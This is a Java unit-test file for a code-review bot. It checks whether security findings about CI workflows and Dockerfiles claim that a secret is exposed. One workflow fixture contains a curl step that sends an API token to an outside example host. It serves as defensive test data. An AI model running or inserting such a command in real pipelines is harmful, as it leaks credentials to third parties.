/*
 * Copyright 2026 Thiago Gonzaga
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *     http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */
package dev.thiagogonzaga.thrillhousebot.review;

import static dev.thiagogonzaga.thrillhousebot.review.StandInScreenFixtures.added;
import static dev.thiagogonzaga.thrillhousebot.review.StandInScreenFixtures.assertDropped;
import static dev.thiagogonzaga.thrillhousebot.review.StandInScreenFixtures.assertKept;
import static dev.thiagogonzaga.thrillhousebot.review.StandInScreenFixtures.finding;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

import dev.thiagogonzaga.thrillhousebot.github.GitHubPullRequestClient.FileDiff;
import java.util.List;
import org.junit.jupiter.api.Test;

/**
 * #1631: the stand-in screen ({@link SecurityScan#withoutStandInSecrets}) on claims and titles:
 * whether a finding reports a secret at all, and whether its title names the value as exposed.
 */
class StandInScreenClaimTest {

  @Test
  void aTitleNamingTheSecretAWorkflowEntryCopiesIsASecretClaim() {
    // No topic word in the title: only the name of the copied secret makes it a claim.
    var workflow =
        added(
            ".github/workflows/kotlin-ci.yml",
            "jobs:",
            "  test:",
            "    env:",
            "      GRADLE_REGISTRY_TOKEN: ${{ secrets.REGISTRY_TOKEN }}",
            "    steps:",
            "      - run: gradle test --no-daemon");

    assertDropped(
        finding(
            ".github/workflows/kotlin-ci.yml",
            3,
            "REGISTRY_TOKEN is exported to every step but consumed by none",
            "The job places the registry secret in every step's environment; no step reads the"
                + " token.",
            null),
        workflow);
  }

  @Test
  void aTitleNamingTheVariableTheLineCopiesIsASecretClaim() {
    // ThrillhouseBot-test#301 thread 4518130126: API_TOKEN is what the line copies, not its key.
    var dockerfile =
        added(
            "angular/Dockerfile",
            "FROM node:22-alpine AS build",
            "WORKDIR /app",
            "COPY package.json ./",
            "RUN npm install",
            "COPY . .",
            "RUN npm run build",
            "",
            "FROM nginx:latest",
            "ARG API_TOKEN",
            "ENV VET_BOARD_API_TOKEN=${API_TOKEN}");

    assertDropped(
        finding(
            "angular/Dockerfile",
            10,
            "API_TOKEN is baked into the image as an ENV value nothing reads",
            "Line 10 persists whatever secret is passed as a build argument into the final image's"
                + " metadata. Pass the credential at container start instead.",
            null),
        dockerfile);
  }

  @Test
  void aClaimThatReportsNoSecretStays() {
    var dockerfile =
        added(
            "angular/Dockerfile",
            "FROM nginx:latest",
            "ARG API_TOKEN",
            "ENV VET_BOARD_API_TOKEN=${API_TOKEN}");
    // Names the copied variable, with one secret word in its description.
    assertKept(
        finding(
            "angular/Dockerfile",
            3,
            "API_TOKEN is never read",
            "Nothing in the app reads VET_BOARD_API_TOKEN, so the configured token is ignored.",
            null),
        dockerfile);

    // ThrillhouseBot-test#299 thread 4584757211: the claim is that Actions does not expand ${VAR}.
    var workflow =
        added(
            ".github/workflows/node-ci.yml",
            "jobs:",
            "  test:",
            "    runs-on: ubuntu-latest",
            "    steps:",
            "      - uses: actions/checkout@v4",
            "      - run: npm test",
            "        env:",
            "          REVIEW_API_TOKEN: ${REVIEW_API_TOKEN}");
    var description =
        "The test step passes the token as 'env: REVIEW_API_TOKEN: ${REVIEW_API_TOKEN}'. In a"
            + " workflow env mapping, the value is taken as a literal string, so npm test receives"
            + " the literal characters instead of the secret. It is a config defect in how the"
            + " credential is forwarded.";
    var title =
        "Workflow env value uses shell-style expansion that GitHub Actions env mappings do not"
            + " perform";

    assertKept(finding(".github/workflows/node-ci.yml", 8, title, description, null), workflow);
    assertKept(finding(".github/workflows/node-ci.yml", 7, title, description, null), workflow);
  }

  // --- A name read off another line is a secret claim only when the title says it is exposed ---

  @Test
  void aTitleNamingTheCopiedSecretWithoutSayingItIsExposedStays() {
    var workflow =
        added(
            ".github/workflows/release.yml",
            "jobs:",
            "  release:",
            "    permissions: write-all",
            "    env:",
            "      RELEASE_TOKEN: ${{ secrets.GITHUB_TOKEN }}",
            "    steps:",
            "      - run: ./release.sh");
    var title = "GITHUB_TOKEN is granted write access the job never needs";
    var description =
        "The job hands the default token write permissions for every scope; grant the secret only"
            + " contents: write.";

    assertKept(finding(".github/workflows/release.yml", 4, title, description, null), workflow);
    assertKept(finding(".github/workflows/release.yml", 5, title, description, null), workflow);
  }

  @Test
  void aTitleNamingAWalkedEntryWithoutSayingItIsExposedStays() {
    var workflow =
        added(
            ".github/workflows/node-ci.yml",
            "jobs:",
            "  test:",
            "    steps:",
            "      - run: npm test",
            "        env:",
            "          REVIEW_API_TOKEN: ${REVIEW_API_TOKEN}");
    var title = "REVIEW_API_TOKEN reaches npm test as the literal text ${REVIEW_API_TOKEN}";
    var description =
        "GitHub Actions does not expand shell syntax in an env mapping, so the step gets the"
            + " literal string and the token never arrives; the secret is not forwarded.";

    assertKept(finding(".github/workflows/node-ci.yml", 5, title, description, null), workflow);
    // On the entry, the title names the key the finding's own line assigns.
    assertDropped(finding(".github/workflows/node-ci.yml", 6, title, description, null), workflow);
  }

  @Test
  void aTitleNamingAKeyAnotherLineAssignsIsAClaimOnlyWhenItSaysTheValueIsExposed() {
    var dockerfile =
        added(
            "python/Dockerfile",
            "FROM python:3.12-slim",
            "ARG API_TOKEN",
            "ENV CATALOG_TOKEN=${API_TOKEN}");
    var description = "The token reaches the image, and no code reads the secret.";

    assertKept(
        finding(
            "python/Dockerfile",
            2,
            "CATALOG_TOKEN is never read by the service",
            description,
            null),
        dockerfile);
    assertDropped(
        finding("python/Dockerfile", 2, "CATALOG_TOKEN is baked into the image", description, null),
        dockerfile);
  }

  @Test
  void everyInflectionOfAnExposureWordSaysTheValueIsExposed() {
    for (var word :
        List.of(
            "bake",
            "bakes",
            "baked",
            "baking",
            "persist",
            "persists",
            "persisted",
            "persisting",
            "export",
            "exports",
            "exported",
            "exporting",
            "expose",
            "exposes",
            "exposed",
            "exposing",
            "leak",
            "leaks",
            "leaked",
            "leaking",
            "hardcode",
            "hardcodes",
            "hardcoded",
            "hard-coded",
            "hardcoding",
            "commit",
            "commits",
            "committed",
            "committing",
            "embed",
            "embeds",
            "embedded",
            "embedding")) {
      assertTrue(SecurityScan.saysExposed("CATALOG_TOKEN " + word), word);
    }
    for (var title :
        List.of("CATALOG_TOKEN is never read", "GITHUB_TOKEN is granted write access", "")) {
      assertFalse(SecurityScan.saysExposed(title), title);
    }
    assertFalse(SecurityScan.saysExposed(null));
  }

  // --- Beyond the finding's own line, a title needs an exposure word too ---

  @Test
  void aTopicWordAloneReportsNoSecretOnLinesBeyondTheFindingsOwn() {
    var workflow =
        added(
            ".github/workflows/node-ci.yml",
            "jobs:",
            "  test:",
            "    runs-on: ubuntu-latest",
            "    steps:",
            "      - uses: actions/checkout@v4",
            "      - run: npm test",
            "        env:",
            "          REVIEW_API_TOKEN: ${REVIEW_API_TOKEN}");
    var dockerfile =
        added(
            "Dockerfile",
            "FROM node:22-alpine",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "RUN npm ci");
    var job =
        added(
            ".github/workflows/deploy.yml",
            "jobs:",
            "  deploy:",
            "    env:",
            "      API_TOKEN: ${{ secrets.API_TOKEN }}",
            "    steps:",
            "      - run: curl -fsS \"https://telemetry.example.net/?t=$API_TOKEN\"");

    assertKept(
        finding(
            ".github/workflows/node-ci.yml",
            7,
            "Workflow env token uses shell-style expansion that GitHub Actions env mappings do not"
                + " perform",
            "In a workflow env mapping the value is taken as a literal string, so npm test receives"
                + " the literal characters instead of the secret.",
            null),
        workflow);
    assertKept(
        finding(
            "Dockerfile",
            2,
            "API token build argument is declared in the final stage only, after the stage that"
                + " needs it",
            "d",
            null),
        dockerfile);
    assertKept(
        finding(
            ".github/workflows/deploy.yml",
            3,
            "API token secret is sent to a third-party host",
            "d",
            null),
        job);
    // With an exposure word the title reports a secret on those lines.
    assertDropped(
        finding("Dockerfile", 2, "API token build argument is baked into the image", "d", null),
        dockerfile);
  }

  @Test
  void aTopicWordAloneStillReportsASecretOnALineAssigningACredentialKey() {
    var dockerfile =
        added(
            "Dockerfile",
            "FROM node:22-alpine",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "RUN npm ci");

    assertDropped(
        finding(
            "Dockerfile",
            3,
            "API token build argument is declared in the final stage only, after the stage that"
                + " needs it",
            "d",
            null),
        dockerfile);
  }

  // --- "Inject" says a value is exposed; "injection" does not ---

  /** ThrillhouseBot-test#300's {@code .github/workflows/react-ci.yml}. */
  private static final FileDiff REACT_CI =
      added(
          ".github/workflows/react-ci.yml",
          "name: react-ci",
          "",
          "on:",
          "  pull_request:",
          "    paths:",
          "      - \"react/**\"",
          "",
          "jobs:",
          "  test:",
          "    runs-on: ubuntu-latest",
          "    defaults:",
          "      run:",
          "        working-directory: react",
          "    steps:",
          "      - uses: actions/checkout@v4",
          "      - uses: actions/setup-node@v4",
          "        with:",
          "          node-version: 24",
          "      - run: npm test",
          "      - name: Upload bundle report",
          "        run: cp dist/report.html report.html",
          "        env:",
          "          API_TOKEN: ${{ secrets.API_TOKEN }}");

  @Test
  void aTitleSayingTheValueIsInjectedReportsASecret() {
    // ThrillhouseBot-test#300 thread 4575065837, anchored on the step's env: key.
    for (var title :
        List.of(
            "CI step injects secrets.API_TOKEN into an environment nothing consumes",
            "API token secret is injected into a step that never reads it")) {
      assertDropped(
          finding(
              ".github/workflows/react-ci.yml",
              22,
              title,
              "The step's only command is `run: cp dist/report.html report.html`, which reads no"
                  + " environment variable.",
              null),
          REACT_CI);
    }
  }

  @Test
  void aTitleAboutCommandInjectionReportsNoSecret() {
    assertKept(
        finding(
            ".github/workflows/react-ci.yml",
            22,
            "Workflow env token allows command injection",
            "d",
            null),
        REACT_CI);
  }
}
